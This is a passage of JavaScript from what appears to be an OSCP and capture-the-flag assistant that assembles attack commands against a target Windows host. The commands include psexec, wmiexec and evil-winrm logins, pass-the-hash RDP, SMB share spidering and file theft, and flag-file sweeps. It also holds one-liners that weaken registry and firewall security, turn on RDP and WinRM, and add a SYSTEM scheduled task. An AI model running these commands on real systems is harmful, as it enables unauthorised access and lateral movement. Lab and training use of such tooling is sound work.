      || (hasFact('winrm.authenticated') && hasUnfilteredAdmin && factVals('winrm.authenticated').some(function (v) {
        var vu = String((v && (v.user || v.username || v.identity)) || '').replace(/^.*[\\\/]/, '').replace(/@.*$/, '').toLowerCase();
        return !!(v && (v.admin === true || (vu && (adminFactUsers.indexOf(vu) >= 0 || /^(?:administrator|admin|system)$/i.test(vu)))));
      }))
      || (factVals('foothold.windows').concat(factVals('access.shell')).some(function (v) {
        if (!v) return false;
        if (v.admin === true || v.elevated === true) return true;
        var vu = String(v.user || v.username || v.identity || '').replace(/^.*[\\\/]/, '').replace(/@.*$/, '').toLowerCase();
        return !!(vu && (/^(?:administrator|system)$/i.test(vu) || (hasUnfilteredAdmin && adminFactUsers.indexOf(vu) >= 0)));
      }));
    var hasLinShell = hasFact('foothold.linux') || (hasFact('access.shell') && isLinux) || hasFact('access.root');
    var hasShell = hasWinShell || hasLinShell || hasFact('access.shell');

    var readableShares = factVals('smb.readable_share').map(function (s) {
      return typeof s === 'string' ? s : (s && (s.share || s.name || s.value) ? (s.share || s.name || s.value) : '');
    }).filter(Boolean);
    var customShares = readableShares.filter(function (s) {
      return !/^(IPC\$|ADMIN\$|C\$|PRINT\$)$/i.test(s);
    });
    var hasReadableShare = readableShares.length > 0 || hasFact('smb.shares') || hasFact('smb.null_session');
    var chosenShare = customShares.filter(function (s) { return !/^(SYSVOL|NETLOGON|Users)$/i.test(s); })[0]
      || customShares[0] || params.share || (ctx.share && ctx.share.indexOf('<') < 0 ? ctx.share : '') || 'SYSVOL';

    var unlocked = !!(hasCred || hasReadableShare || hasShell || isAdmin || hasFreeswitchEsl || hasFact('access.command_exec'));

    var localFlagCaptured = hasFact('objective.local_flag');
    var rootFlagCaptured = hasFact('objective.root_flag');
    var localFlagOnHost = factVals('objective.local_flag').some(function (v) { return v && v.on_host === true; });
    var rootFlagOnHost = factVals('objective.root_flag').some(function (v) { return v && v.on_host === true; });

    var locatedFlags = factVals('objective.flag_located');
    var localLocObj = factVals('objective.flag_located_local').filter(function (v) { return v && v.path; })[0]
      || locatedFlags.filter(function (v) { return v && (v.slot === 'local' || v.slot === 'user') && v.path; })[0];
    var rootLocObj = factVals('objective.flag_located_root').filter(function (v) { return v && v.path; })[0]
      || locatedFlags.filter(function (v) { return v && v.slot === 'root' && v.path; })[0];
    var hasVerifiedLocalPath = hasFact('objective.flag_located_local') || !!(localLocObj && localLocObj.path) || !!(ctx.flag_path_local && ctx.flag_path_local.indexOf('{{') < 0);
    var hasVerifiedRootPath = hasFact('objective.flag_located_root') || !!(rootLocObj && rootLocObj.path) || !!(ctx.flag_path_root && ctx.flag_path_root.indexOf('{{') < 0);
    var isOscpScope = !!(eng && ((eng.ui && /oscp/i.test(eng.ui.lens || '')) || (eng.profile && /oscp|pwk|offsec/i.test(eng.profile.platform || ''))));
    var defaultLocalFlagName = isOscpScope ? 'local.txt' : 'user.txt';
    var defaultRootFlagName = isOscpScope ? 'proof.txt' : 'root.txt';
    var userFlagWinPath = (localLocObj && localLocObj.path) || (ctx.flag_path_local && ctx.flag_path_local.indexOf('{{') < 0 ? ctx.flag_path_local : '') || ('C:\\Users\\' + (user || 'Public') + '\\Desktop\\' + defaultLocalFlagName);
    var rootFlagWinPath = (rootLocObj && rootLocObj.path) || (ctx.flag_path_root && ctx.flag_path_root.indexOf('{{') < 0 ? ctx.flag_path_root : '') || ('C:\\Users\\Administrator\\Desktop\\' + defaultRootFlagName);
    var userShareRelPath = userFlagWinPath.replace(/^[A-Za-z]:\\Users\\/i, '').replace(/^[\\\/]+/, '');

    var localFlagCapturedRemotely = !!(localFlagCaptured && !localFlagOnHost);
    var localFlagSweptEmptyDeck = hasFact('host.user_flag_sweep_empty') || hasFact('host.system_flag_sweep_complete');
    var needsBothFlagsOnHost = (!localFlagOnHost && !localFlagSweptEmptyDeck) && (isAdmin || hasRoot || localFlagCapturedRemotely);

    var nxcBaseAuth = useHashAuth
      ? ("-u '" + activeUser + "' -H '" + activeHash + "'")
      : ("-u '" + activeUser + "' -p '" + (password || '{{password}}') + "'");
    var nxcAuth = nxcBaseAuth + (isLocalAuthRealm ? ' --local-auth' : '');
    var smbClientAuth = useHashAuth
      ? ("-U '" + domPrefix + activeUser + "%" + activeHash + "' --pw-nt-hash")
      : ("-U '" + domPrefix + activeUser + "%" + (password || '{{password}}') + "'");
    var smbmapAuth = useHashAuth
      ? ("-u '" + activeUser + "' -p 'aad3b435b51404eeaad3b435b51404ee:" + activeHash + "'")
      : ("-u '" + activeUser + "' -p '" + (password || '{{password}}') + "'");
    var impacketIdent = domPrefix + activeUser + (useHashAuth ? '' : (':' + (password || '{{password}}'))) + '@' + target;
    var impacketAuthFlags = useHashAuth ? (' -hashes :' + activeHash) : '';
    var winrmSslOnly = isWinrmSslOnly(facts);
    var hasAdDomForDeck = hasFact('ad.domain_known') || hasFact('ad.domain_controller') || hasFact('kerberos.reachable') || hasFact('port:88')
      || (domain && domain.indexOf('.') > 0 && domain.toLowerCase() !== 'workgroup');
    var rdpDomainVal = effAuthDomain;
    if (isLocalAuthRealm || !rdpDomainVal) {
      if (!isLinuxOnly && (!hasAdDomForDeck || isLocalAuthRealm)) rdpDomainVal = '.';
    } else if (/^\d{1,3}(?:\.\d{1,3}){3}$/.test(rdpDomainVal) || /^workgroup$/i.test(rdpDomainVal) || (!hasAdDomForDeck && (hasFact('host.workgroup') || rdpDomainVal.indexOf('.') < 0))) {
      rdpDomainVal = '.';
    }
    var evilWinrmAuth = (winrmSslOnly ? '-S ' : '') + (useHashAuth
      ? ("-i " + target + " -u '" + activeUser + "' -H '" + activeHash + "'")
      : ("-i " + target + " -u '" + activeUser + "' -p '" + (password || '{{password}}') + "'"));
    var bloodyAuth = useHashAuth
      ? ("--host " + target + " -d " + (domain || '{{domain}}') + " -u '" + activeUser + "' -p ':" + activeHash + "'")
      : ("--host " + target + " -d " + (domain || '{{domain}}') + " -u '" + activeUser + "' -p '" + (password || '{{password}}') + "'");
    var xfreerdpDomFlag = rdpDomainVal ? (" /d:'" + rdpDomainVal + "'") : '';
    var xfreerdpAuth = useHashAuth
      ? ("/v:" + target + xfreerdpDomFlag + " /u:'" + activeUser + "' /pth:" + activeHash)
      : ("/v:" + target + xfreerdpDomFlag + " /u:'" + activeUser + "' /p:'" + (password || '{{password}}') + "'");
    var rdpEnableWinCmd = '(reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f & reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server\\WinStations\\RDP-Tcp" /v UserAuthentication /t REG_DWORD /d 0 /f & reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa" /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f & netsh advfirewall firewall set rule group="remote desktop" new enable=Yes & netsh advfirewall firewall add rule name=RDP dir=in action=allow protocol=TCP localport=3389 & sc config TermService start= auto & net start TermService)';
    var winrmEnableWinCmd = '(reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WinRM\\Service" /v AllowAutoConfig /t REG_DWORD /d 1 /f & reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WinRM\\Service" /v IPv4Filter /t REG_SZ /d "*" /f & reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WinRM\\Service" /v IPv6Filter /t REG_SZ /d "*" /f & reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f & netsh advfirewall firewall add rule name=WinRM dir=in action=allow protocol=TCP localport=5985 & sc config WinRM start= auto & net stop WinRM & net start WinRM & schtasks /create /tn WinRMInit /tr "powershell.exe -NoProfile -Command Enable-PSRemoting -Force" /sc ONSTART /ru SYSTEM /f & schtasks /run /tn WinRMInit & ping -n 5 127.0.0.1 >nul & schtasks /delete /tn WinRMInit /f)';

    var deckVariantSel = (eng.ui && eng.ui.deckVariantSel) || {};
    var deckParams = (eng.ui && eng.ui.deckParams) || {};

    function winProofVariants(paths, preferPs, isPathVerified) {
      var list = Array.isArray(paths) ? paths : [paths];
      var isSingleRoot = list.length === 1 && /proof\.txt|root\.txt/i.test(list[0]);
      var singleNames = isSingleRoot ? 'proof.txt root.txt' : 'local.txt user.txt';
      var singleRootFiles = isSingleRoot ? 'C:\\proof.txt C:\\root.txt' : 'C:\\local.txt C:\\user.txt';
      var cmdTypeUnquoted = list.map(function (p) { return p.indexOf(' ') >= 0 ? ('type "' + p + '"') : ('type ' + p); }).join(' & ');
      var psPaths = list.slice();
      if (!isPathVerified && list.length === 1) {
        var wildProfilePath = list[0].replace(/^([A-Za-z]:\\Users\\[^\\]+)\\/i, '$1.*\\');
        if (wildProfilePath !== list[0]) psPaths.push(wildProfilePath);
      }
      var psGet = psPaths.map(function (p) { return '"' + p + '"'; }).join(', ');
      var psSingleFilter = isSingleRoot ? '*root*.txt,*proof*.txt' : '*user*.txt,*local*.txt';
      var uacCmdSuffix = ' & (net session >nul 2>&1 || (echo [!] UAC SPLIT-TOKEN: Non-elevated RDP cmd.exe cannot read C:\\Users\\Administrator! Opening elevated Admin cmd.exe - click Yes and run there: & powershell -NoP -c Start-Process cmd -Verb RunAs))';
      var uacPsSuffix = '; if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) { Write-Warning \'UAC SPLIT-TOKEN: Non-elevated RDP shell cannot read C:\\Users\\Administrator! Launching elevated Admin PowerShell...\'; Start-Process powershell -Verb RunAs }';
      var includeUacRunAs = uacFilteredAdmin && (list.length > 1 || isSingleRoot);
      var guessNote = !isPathVerified
        ? ('EDUCATED GUESS: Assumes ' + list.join(' + ') + ' before verifying the exact path - switch to the auto-find variant pill above to sweep all C:\\Users\\*\\Desktop profiles automatically, or locate the flag path first.')
        : '';
      if (includeUacRunAs) {
        guessNote = (guessNote ? (guessNote + ' ') : '') + 'UAC split-token active: in RDP, open cmd.exe via Run as administrator (or Start-Process cmd -Verb RunAs) before reading C:\\Users\\Administrator.';
      }
      var singleCmdHasSpace = list.length === 1 && list[0].indexOf(' ') >= 0;
      var vCmdCommand = list.length === 1
        ? (includeUacRunAs
            ? ('cmd /c "whoami & hostname & ipconfig & ' + (singleCmdHasSpace ? ('type "' + list[0] + '"') : cmdTypeUnquoted) + uacCmdSuffix + '"')
            : (!singleCmdHasSpace
                ? ('cmd /c "whoami & hostname & ipconfig & ' + cmdTypeUnquoted + '"')
                : ('(whoami & hostname & ipconfig & type "' + list[0] + '")')))
        : ('(whoami & hostname & ipconfig & type "' + list[0] + '" & echo. & whoami & hostname & ipconfig & type "' + list[1] + '"' + ((!isPathVerified || uacFilteredAdmin) ? uacCmdSuffix : '') + ')');
      var vPsCommand = list.length === 1
        ? ('whoami; hostname; ipconfig; Get-Content ' + psGet + ' -Force -ErrorAction SilentlyContinue' + (includeUacRunAs ? uacPsSuffix : ''))
        : ('whoami; hostname; ipconfig; Get-Content "' + list[0] + '" -Force -ErrorAction SilentlyContinue; ""; whoami; hostname; ipconfig; Get-Content "' + list[1] + '" -Force -ErrorAction SilentlyContinue' + ((!isPathVerified || uacFilteredAdmin) ? uacPsSuffix : ''));
      var vCmdFindCommand = list.length === 1
        ? ('cmd /c "whoami & hostname & ipconfig & (for /f %d in (\'dir /b /ad C:\\Users 2^>nul\') do @for %n in (' + singleNames + ') do @if exist C:\\Users\\%d\\Desktop\\%n (echo --- C:\\Users\\%d\\Desktop\\%n --- & type C:\\Users\\%d\\Desktop\\%n 2>nul)) & for %f in (' + singleRootFiles + ') do @if exist %f (echo --- %f --- & type %f 2>nul)' + (includeUacRunAs ? uacCmdSuffix : '') + '"')
        : ('cmd /c "whoami & hostname & ipconfig & (for /f %d in (\'dir /b /ad C:\\Users 2^>nul\') do @for %n in (local.txt user.txt) do @if exist C:\\Users\\%d\\Desktop\\%n (echo --- C:\\Users\\%d\\Desktop\\%n --- & type C:\\Users\\%d\\Desktop\\%n 2>nul)) & for %f in (C:\\local.txt C:\\user.txt) do @if exist %f (echo --- %f --- & type %f 2>nul) & echo. & whoami & hostname & ipconfig & (for /f %d in (\'dir /b /ad C:\\Users 2^>nul\') do @for %n in (proof.txt root.txt) do @if exist C:\\Users\\%d\\Desktop\\%n (echo --- C:\\Users\\%d\\Desktop\\%n --- & type C:\\Users\\%d\\Desktop\\%n 2>nul)) & for %f in (C:\\proof.txt C:\\root.txt) do @if exist %f (echo --- %f --- & type %f 2>nul)' + (includeUacRunAs ? uacCmdSuffix : '') + '"');
      var vPsFindCommand = list.length === 1
        ? ('whoami; hostname; ipconfig; Get-ChildItem -Path C:\\Users -Include ' + psSingleFilter + ' -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object { "--- $($_.FullName) ---"; Get-Content $_.FullName -Force }' + (includeUacRunAs ? uacPsSuffix : ''))
        : ('whoami; hostname; ipconfig; Get-ChildItem -Path C:\\Users -Include *user*.txt,*local*.txt -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object { "--- $($_.FullName) ---"; Get-Content $_.FullName -Force }; ""; whoami; hostname; ipconfig; Get-ChildItem -Path C:\\Users -Include *root*.txt,*proof*.txt -Recurse -Force -ErrorAction SilentlyContinue | ForEach-Object { "--- $($_.FullName) ---"; Get-Content $_.FullName -Force }' + uacPsSuffix);
      var vCmd = { id: 'cmd', label: 'cmd.exe', tool: 'cmd', locus: 'onhost', isEducatedGuess: !isPathVerified, verifiedPath: !!isPathVerified, note: guessNote, command: vCmdCommand };
      var vPs = { id: 'powershell', label: 'PowerShell', tool: 'powershell', locus: 'onhost', isEducatedGuess: !isPathVerified, verifiedPath: !!isPathVerified, note: guessNote, command: vPsCommand };
      var vCmdFind = { id: 'cmd-search', label: 'cmd (auto-find)', tool: 'cmd', locus: 'onhost', isEducatedGuess: false, verifiedPath: true, note: 'Self-locating one-liner: sweeps all C:\\Users\\*\\Desktop profiles and prints ' + (list.length > 1 ? 'separate whoami + hostname + ipconfig blocks for local.txt and proof.txt.' : 'whoami, hostname, ipconfig, and the matching flag file.'), command: vCmdFindCommand };
      var vPsFind = { id: 'ps-search', label: 'PS (auto-find)', tool: 'powershell', locus: 'onhost', isEducatedGuess: false, verifiedPath: true, note: 'Self-locating PowerShell one-liner: sweeps all C:\\Users profiles and prints ' + (list.length > 1 ? 'separate identity + IP blocks for local.txt and proof.txt.' : 'identity, IP, and the matching flag.'), command: vPsFindCommand };
      return preferPs ? [vPs, vCmd, vPsFind, vCmdFind] : [vCmd, vPs, vCmdFind, vPsFind];
    }

    // Tab 1: Flags & Proof (On-Host Proof lanes ordered FIRST for OSCP/OffSec compliance)
    var flagLanes = [];
    if (!isLinuxOnly) {
      var adminShellVariants = [
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'evil-winrm', label: 'evil-winrm', tool: 'evil-winrm', locus: 'remote', command: "evil-winrm " + evilWinrmAuth },
              { id: 'xfreerdp', label: 'xfreerdp3', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." },
              { id: 'nxc', label: 'nxc smb -x', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " -x '(whoami & hostname & ipconfig & (for /f %d in (\"dir /b /ad C:\\Users 2^>nul\") do @for %n in (local.txt user.txt) do @if exist C:\\Users\\%d\\Desktop\\%n (echo --- C:\\Users\\%d\\Desktop\\%n --- & type C:\\Users\\%d\\Desktop\\%n 2>nul)) & echo. & whoami & hostname & ipconfig & (for /f %d in (\"dir /b /ad C:\\Users 2^>nul\") do @for %n in (proof.txt root.txt) do @if exist C:\\Users\\%d\\Desktop\\%n (echo --- C:\\Users\\%d\\Desktop\\%n --- & type C:\\Users\\%d\\Desktop\\%n 2>nul)))'" }
            ];
      if (uacFilteredAdmin) {
        adminShellVariants = adminShellVariants.filter(function (v) {
          return v.id === 'xfreerdp' || v.id === 'evil-winrm';
        });
      }
      var openAdminDefaultVar = uacFilteredAdmin
        ? (hasRdp ? 'xfreerdp' : (hasWinrm ? 'evil-winrm' : 'xfreerdp'))
        : (hasWinrm ? 'evil-winrm' : (hasRdp ? 'xfreerdp' : 'psexec'));
      var openAdminTool = openAdminDefaultVar === 'xfreerdp' ? 'xfreerdp3' : (openAdminDefaultVar === 'evil-winrm' ? 'evil-winrm' : 'impacket-psexec');
      var openAdminLocus = 'remote';
      if (!hasSecretForAuth && (hasInteractiveAdminShell || hasWinShell)) {
        adminShellVariants = [{ id: 'active-shell', label: 'Active Shell Session', tool: 'cmd', locus: 'onhost', note: 'Interactive SYSTEM / reverse shell already held (no WinRM/RDP/SMB password credential held). Verify privilege level and capture proof below.', command: 'whoami /all' }];
        openAdminDefaultVar = 'active-shell';
        openAdminTool = 'cmd';
        openAdminLocus = 'onhost';
      }
      var openAdminShellStep = {
            id: 'open-admin-shell',
            label: 'Open Interactive Admin Shell',
            tool: openAdminTool,
            locus: openAdminLocus,
            done: hasInteractiveAdminShell,
            note: openAdminDefaultVar === 'active-shell'
              ? 'Active SYSTEM / elevated on-host shell already held. Use this shell to capture proof.txt directly.'
              : 'Spawns a full interactive SYSTEM / Administrator shell over SMB (psexec), WMI (wmiexec), WinRM (evil-winrm), or RDP (xfreerdp3 with local ./ share mounted at \\\\tsclient\\share). In RDP, open cmd.exe as Administrator so UAC does not block C:\\Users\\Administrator.',
            selectedVariantId: openAdminDefaultVar,
            variants: adminShellVariants
          };
      var captureRootProofStep = {
            id: 'capture-root-proof',
            label: 'Proof Flag On-Host',
            tool: 'cmd',
            locus: 'onhost',
            done: rootFlagOnHost,
            selectedVariantId: hasVerifiedRootPath ? 'cmd' : 'cmd-search',
            isEducatedGuess: !hasVerifiedRootPath,
            verifiedPath: !!hasVerifiedRootPath,
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: 'Run inside your Administrator shell to print whoami, hostname, ipconfig, and ONLY proof.txt in one clean frame for your Proof Flag screenshot.',
            variants: winProofVariants([rootFlagWinPath], false, hasVerifiedRootPath)
          };
      var captureUserProofAdminStep = {
            id: 'capture-user-proof-admin',
            label: 'User Flag On-Host',
            tool: 'cmd',
            locus: 'onhost',
            done: localFlagOnHost,
            selectedVariantId: hasVerifiedLocalPath ? 'cmd' : 'cmd-search',
            isEducatedGuess: !hasVerifiedLocalPath,
            verifiedPath: !!hasVerifiedLocalPath,
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: 'Run inside your Administrator shell to print its own whoami, hostname, ipconfig, and ONLY local.txt in a separate frame for your User Flag screenshot.',
            variants: winProofVariants([userFlagWinPath], false, hasVerifiedLocalPath)
          };
      var runCombinedProofStep = {
            id: 'run-combined-proof',
            label: 'Both Flags (2 ipconfig Blocks)',
            tool: 'cmd',
            locus: 'onhost',
            done: localFlagOnHost && rootFlagOnHost,
            selectedVariantId: (hasVerifiedLocalPath && hasVerifiedRootPath) ? 'cmd' : 'cmd-search',
            isEducatedGuess: !(hasVerifiedLocalPath && hasVerifiedRootPath),
            verifiedPath: !!(hasVerifiedLocalPath && hasVerifiedRootPath),
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: 'Prints two complete whoami + hostname + ipconfig blocks (Block 1 for local.txt, Block 2 for proof.txt) so each flag has its own ipconfig block.',
            variants: winProofVariants([userFlagWinPath, rootFlagWinPath], false, hasVerifiedLocalPath && hasVerifiedRootPath)
          };
      var bothFlagsSteps = [openAdminShellStep];
      if (!localFlagOnHost && !localFlagSweptEmptyDeck) {
        bothFlagsSteps.push(captureUserProofAdminStep, captureRootProofStep);
        bothFlagsSteps.push(runCombinedProofStep);
      } else {
        bothFlagsSteps.push(captureRootProofStep);
      }
      flagLanes.push(pcMakeLane({
        id: 'both-flags-onhost',
        actionId: 'flag-hunt-root-windows',
        title: 'Capture Root & User Flag Proofs On-Host',
        sub: 'Admin Shell -> Individual proof.txt & local.txt Screenshots',
        locked: !(isAdmin && (hasWinrm || hasRdp || (hasUnfilteredAdmin && hasSmb) || hasWinShell)),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'Needs RDP or WinRM (UAC-Filtered)' : 'Port 445 / 5985 Closed'),
        done: localFlagOnHost && rootFlagOnHost,
        steps: bothFlagsSteps
      }, deckVariantSel));

      var hasWinSshFoothold = !!(hasSsh && hasFact('ssh.authenticated') && !hasFact('winrm.authenticated'));
      var userShellVariants = [
              { id: 'evil-winrm', label: 'evil-winrm', tool: 'evil-winrm', locus: 'remote', command: "evil-winrm " + evilWinrmAuth },
              { id: 'ssh', label: 'ssh', tool: 'ssh', locus: 'remote', command: "ssh -o StrictHostKeyChecking=no '" + activeUser + "'@" + target },
              { id: 'xfreerdp', label: 'xfreerdp3', tool: 'xfreerdp3', locus: 'remote', command: "xfreerdp3 " + xfreerdpAuth + " /cert:ignore /tls:seclevel:0 +clipboard /dynamic-resolution /drive:share,." },
              { id: 'psexec', label: 'psexec', tool: 'impacket-psexec', locus: 'remote', command: "impacket-psexec '" + impacketIdent + "'" + impacketAuthFlags },
              { id: 'wmiexec', label: 'wmiexec', tool: 'impacket-wmiexec', locus: 'remote', command: "impacket-wmiexec '" + impacketIdent + "'" + impacketAuthFlags }
            ];
      var openUserDefaultVar = hasWinSshFoothold ? 'ssh' : (hasWinrm ? 'evil-winrm' : (hasRdp ? 'xfreerdp' : 'psexec'));
      var openUserTool = hasWinSshFoothold ? 'ssh' : (hasWinrm ? 'evil-winrm' : (hasRdp ? 'xfreerdp3' : 'impacket-psexec'));
      var openUserLocus = 'remote';
      if (!hasSecretForAuth && hasWinShell && !hasWinSshFoothold) {
        userShellVariants = [{ id: 'active-shell', label: 'Active Shell Session', tool: 'cmd', locus: 'onhost', note: 'Active on-host reverse/local shell already held (no WinRM/RDP/SMB password credential held).', command: 'whoami /all' }];
        openUserDefaultVar = 'active-shell';
        openUserTool = 'cmd';
        openUserLocus = 'onhost';
      }
      flagLanes.push(pcMakeLane({
        id: 'user-onhost-proof',
        actionId: 'flag-hunt-windows',
        title: 'Get On Host & Capture User Proof',
        sub: 'Interactive Shell + On-Host Proof Frame',
        locked: !(((hasWinrm || hasRdp) && hasCred && hasSecretForAuth) || hasWinSshFoothold || (hasUnfilteredAdmin && hasSmb && hasSecretForAuth) || hasWinShell),
        lockReason: (hasWinrm || hasRdp) && !(hasCred && hasSecretForAuth) ? 'Requires Credential' : 'Ports 5985/3389 Closed (Needs Admin or Shell)',
        done: localFlagOnHost,
        steps: [
          {
            id: 'open-user-shell',
            label: 'Open Interactive Host Session',
            tool: openUserTool,
            locus: openUserLocus,
            done: hasWinShell,
            note: openUserDefaultVar === 'active-shell'
              ? 'Active reverse / on-host shell session already held. Use it to capture local.txt directly.'
              : 'Connects to the target host so you can run the proof command inside an interactive shell (xfreerdp3 mounts your current directory as \\\\tsclient\\share).',
            selectedVariantId: openUserDefaultVar,
            variants: userShellVariants
          },
          {
            id: 'capture-user-proof',
            label: 'Capture User Proof On-Host',
            tool: (hasWinrm && !hasRdp) ? 'powershell' : 'cmd',
            locus: 'onhost',
            done: localFlagOnHost,
            isEducatedGuess: !hasVerifiedLocalPath,
            verifiedPath: hasVerifiedLocalPath,
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: 'Run inside your target shell (toggle cmd.exe or PowerShell) and paste the output back to record on-host proof.',
            variants: winProofVariants([userFlagWinPath], !!(hasWinrm && !hasRdp), hasVerifiedLocalPath)
          }
        ]
      }, deckVariantSel));

      flagLanes.push(pcMakeLane({
        id: 'user-smb-share',
        actionId: 'flag-hunt-windows',
        title: 'User Flag via SMB Share (From Kali)',
        sub: 'Port 445 · No interactive shell required',
        locked: !(hasCred && hasSecretForAuth && hasSmb),
        lockReason: !hasSmb ? 'Port 445 Closed' : 'Requires Credential',
        done: localFlagCaptured,
        steps: [
          {
            id: 'locate-user-smb',
            label: 'Locate user.txt on Users Share',
            tool: 'nxc',
            locus: 'remote',
            done: hasVerifiedLocalPath || localFlagCaptured,
            note: 'Spiders readable SMB shares from Kali to find the exact path to user.txt.',
            variants: [
              { id: 'nxc', label: 'nxc --spider', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --spider Users --regex \"(local|proof|user|root|flag)\\.txt$\"" },
              { id: 'smbmap', label: 'smbmap -R', tool: 'smbmap', locus: 'remote', command: "smbmap -H " + target + " " + smbmapAuth + " -R Users --depth 5" },
              { id: 'smbclient', label: 'smbclient recurse', tool: 'smbclient', locus: 'remote', command: "smbclient //" + target + "/Users " + smbClientAuth + " -c 'recurse; ls'" }
            ]
          },
          {
            id: 'read-user-smb',
            label: 'Download & Print user.txt',
            tool: 'smbclient',
            locus: 'remote',
            done: localFlagCaptured,
            isEducatedGuess: !hasVerifiedLocalPath,
            verifiedPath: hasVerifiedLocalPath,
            guessBadge: 'Educated Guess',
            note: hasVerifiedLocalPath
              ? 'Downloads user.txt from the verified Users share path and prints it in your Kali terminal.'
              : ('EDUCATED GUESS: Assumes ' + userFlagWinPath + ' before Step 1 is run - run Step 1 first to verify the exact path, or try this default path directly as a shortcut.'),
            variants: [
              { id: 'smbclient', label: 'smbclient get', tool: 'smbclient', locus: 'remote', command: "smbclient //" + target + "/Users " + smbClientAuth + " -c 'get \"" + userShareRelPath + "\" user.txt' && cat user.txt" },
              { id: 'smbclient-stdout', label: 'smbclient stdout', tool: 'smbclient', locus: 'remote', command: "smbclient //" + target + "/Users " + smbClientAuth + " -c 'get \"" + userShareRelPath + "\" -'" },
              { id: 'nxc', label: 'nxc --get-file', tool: 'nxc', locus: 'remote', command: "nxc smb " + target + " " + nxcAuth + " --share Users --get-file '" + userShareRelPath + "' user.txt && cat user.txt" }
            ]
          }
        ]
      }, deckVariantSel));

      flagLanes.push(pcMakeLane({
        id: 'user-winrm-remote',
        actionId: 'flag-hunt-windows',
        title: 'User Flag via WinRM (From Kali)',
        sub: 'Port 5985 · One-shot PowerShell',
        locked: !(hasCred && hasSecretForAuth && hasWinrm),
        lockReason: !hasWinrm ? 'Port 5985 Closed' : 'Requires Credential',
        done: localFlagCaptured,
        steps: [
          {
            id: 'locate-user-winrm',
            label: 'Locate user.txt via WinRM',
            tool: 'nxc',
            locus: 'remote',
            done: hasVerifiedLocalPath || localFlagCaptured,
            variantLabel: 'Shell:',
            note: 'Searches C:\\Users\\*\\Desktop for user.txt over WinRM without an interactive session.',
            variants: [
              { id: 'ps-winrm', label: 'PowerShell (-X)', tool: 'nxc', locus: 'remote', command: "nxc winrm " + target + " " + nxcAuth + " -X \"Get-ChildItem 'C:\\Users\\*\\Desktop' -Recurse -Force -Include *user*.txt,*local*.txt -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName\"" },
              { id: 'cmd-winrm', label: 'cmd.exe (-x)', tool: 'nxc', locus: 'remote', command: "nxc winrm " + target + " " + nxcAuth + " -x 'for /d %d in (C:\\Users\\*) do @dir /b /s /a-d \"%d\\Desktop\\*user*.txt\" \"%d\\Desktop\\*local*.txt\" 2>nul'" }
            ]
          },
          {
            id: 'read-user-winrm',
            label: 'Read user.txt via WinRM',
            tool: 'nxc',
            locus: 'remote',
            done: localFlagCaptured,
            isEducatedGuess: !hasVerifiedLocalPath,
            verifiedPath: hasVerifiedLocalPath,
            guessBadge: 'Educated Guess',
            variantLabel: 'Shell:',
            note: hasVerifiedLocalPath
              ? 'Prints whoami, hostname, ipconfig, and user.txt from the verified path remotely over WinRM.'
              : ('EDUCATED GUESS: Assumes ' + userFlagWinPath + ' before Step 1 is run - run Step 1 first to verify the exact path, or switch to the auto-search variant.'),
            variants: [
              { id: 'ps-read-winrm', label: 'PowerShell (-X)', tool: 'nxc', locus: 'remote', isEducatedGuess: !hasVerifiedLocalPath, verifiedPath: hasVerifiedLocalPath, command: "nxc winrm " + target + " " + nxcAuth + " -X 'whoami; hostname; ipconfig; Get-Content \"" + userFlagWinPath + "\" -Force -EA 0; exit 0'" },
              { id: 'cmd-read-winrm', label: 'cmd.exe (-x)', tool: 'nxc', locus: 'remote', isEducatedGuess: !hasVerifiedLocalPath, verifiedPath: hasVerifiedLocalPath, command: "nxc winrm " + target + " " + nxcAuth + " -x 'whoami & hostname & ipconfig & type \"" + userFlagWinPath + "\"'" },
              { id: 'ps-search-winrm', label: 'PS (auto-search)', tool: 'nxc', locus: 'remote', isEducatedGuess: false, verifiedPath: true, note: 'Self-locating WinRM one-liner: sweeps all C:\\Users\\*\\Desktop profiles and prints identity, IP, and user.txt.', command: "nxc winrm " + target + " " + nxcAuth + " -X 'whoami; hostname; ipconfig; Get-Content C:\\Users\\*\\Desktop\\local.txt,C:\\Users\\*\\Desktop\\user.txt,C:\\local.txt,C:\\user.txt -Force -EA 0; exit 0'" }
            ]
          }
        ]
      }, deckVariantSel));

      flagLanes.push(pcMakeLane({
        id: 'root-smb-exec',
        actionId: 'flag-hunt-root-windows',
        title: 'Root Flag via Admin Remote Exec (From Kali)',
        sub: 'Port 445 / 135 · Instant One-Liner',
        locked: !(hasUnfilteredAdmin && hasSmb),
        lockReason: !isAdmin ? 'Needs Admin' : (uacFilteredAdmin ? 'UAC-Filtered (Use RDP / RunAs)' : 'Port 445 Closed'),
        done: rootFlagCaptured,
        steps: [
          {
            id: 'exec-root-remote',
            label: 'Dump Root Flag',
